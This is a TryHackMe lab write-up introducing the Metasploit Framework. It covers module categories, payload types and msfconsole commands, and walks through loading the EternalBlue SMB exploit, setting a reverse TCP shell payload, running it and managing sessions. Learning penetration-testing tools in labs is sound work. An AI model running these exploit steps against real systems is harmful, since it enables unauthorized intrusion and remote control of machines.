# Metasploit: The Basics

> **Practiced on TryHackMe Room:** [Metasploit: The Basics](https://tryhackme.com/room/metasploitthebasics)

In this write-up, I cover the basic functions and usage of the Metasploit Framework, based on the TryHackMe room listed above. This room is meant only to build familiarity with the tool. A lab machine is provided, but there are no instructions or flags to complete, the room simply explains the tool's core functions and usage.

## Introduction

Metasploit Framework is a structured toolkit that organizes thousands of known exploits, pairs them with the appropriate payloads, and provides a consistent interface for configuring, launching, and managing attacks across an entire network.

## Core Concepts and Module Types

- **Vulnerability** — a design, coding, or configuration flaw in a target system.
- **Exploit** — a piece of code that takes advantage of a specific vulnerability.
- **Payload** — the code that runs on the target system once the exploit succeeds.

### Seven Module Categories

1. Exploit
2. Auxiliary
3. Payloads
4. Post-Exploitation
5. Encoders
6. NOPS (No Operation)
7. Evasion

### Payload Types: Singles, Stagers, and Stages

- **Singles** (also called inline payloads) are self-contained; the entire payload is delivered in a single package.
  - `windows/x64/shell_reverse_tcp` — note the underscore (`_`) between `shell` and `reverse`.
- **Stagers** are small, lightweight payloads whose only job is to establish a communication channel between the attacker and the target.
  - `windows/x64/shell/reverse_tcp` — note the forward slash (`/`) between `shell` and `reverse`.
- **Stages** are the larger payload components downloaded by a stager once that channel is established.

## Navigating msfconsole

The Metasploit Framework console can be opened by typing `msfconsole` in the terminal. One convenient feature of `msfconsole` is that it supports nearly all standard Linux commands, with the exception of shell output piping.

Examples:

```bash
msf > whoami
[*] exec: whoami

root
msf > ip -br a show eth0
[*] exec: ip -br a show eth0

eth0             DOWN
```

### Using Help

```bash
msf6 > help search
```

### History

```bash
msf6 > history
```

### Searching for Modules

```bash
msf6 > search eternalblue
```

### Filtered Search

```bash
msf6 > search type:auxiliary name:smb
```

### Inspecting a Module with Info

```bash
msf6 > info exploit/windows/smb/ms17_010_eternalblue
```

A module's numerical index can be used instead, for example, if the exploit's number in a search result is `0`:

```bash
msf6 > info 0
```

## Configuring and Running Modules

Selecting a module with `use`:

```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) >
```

Returning to the previous context:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > back
msf6 >
```

Checking the options on a selected exploit:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > show options
```

Setting parameters:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS <Target_IP>
RHOSTS => <Target_IP>
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LPORT 5555
LPORT => 5555
```

Clearing a single parameter:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > unset RHOSTS
Unsetting RHOSTS...
```

Resetting all parameters:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > unset all
Flushing datastore...
```

Setting and unsetting global values, which persist across modules:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > setg RHOSTS <Target_IP>
RHOSTS => <Target_IP>

msf6 > unsetg RHOSTS
Unsetting RHOSTS...
```

Setting a payload:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > set PAYLOAD windows/x64/shell/reverse_tcp
PAYLOAD => windows/x64/shell/reverse_tcp
```

Checking whether a target is likely vulnerable before exploiting:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > check
```

Running the module (either `exploit` or `run` works):

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit
```

Running the module in the background:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit -z
```

## Managing Sessions

Backgrounding a session (the `background` command or `CTRL+Z` both work):

```bash
meterpreter > background
[*] Backgrounding session 1...
msf6 exploit(windows/smb/ms17_010_eternalblue) >
```

Listing active sessions:

```bash
msf6 > sessions
```

Interacting with a session (the number after `-i` is the session ID):

```bash
msf6 > sessions -i 1
```

Closing a session (the number after `-k` is the session ID):

```bash
msf6 > sessions -k 2
```

Killing all active sessions:

```bash
msf6 > sessions -K
```
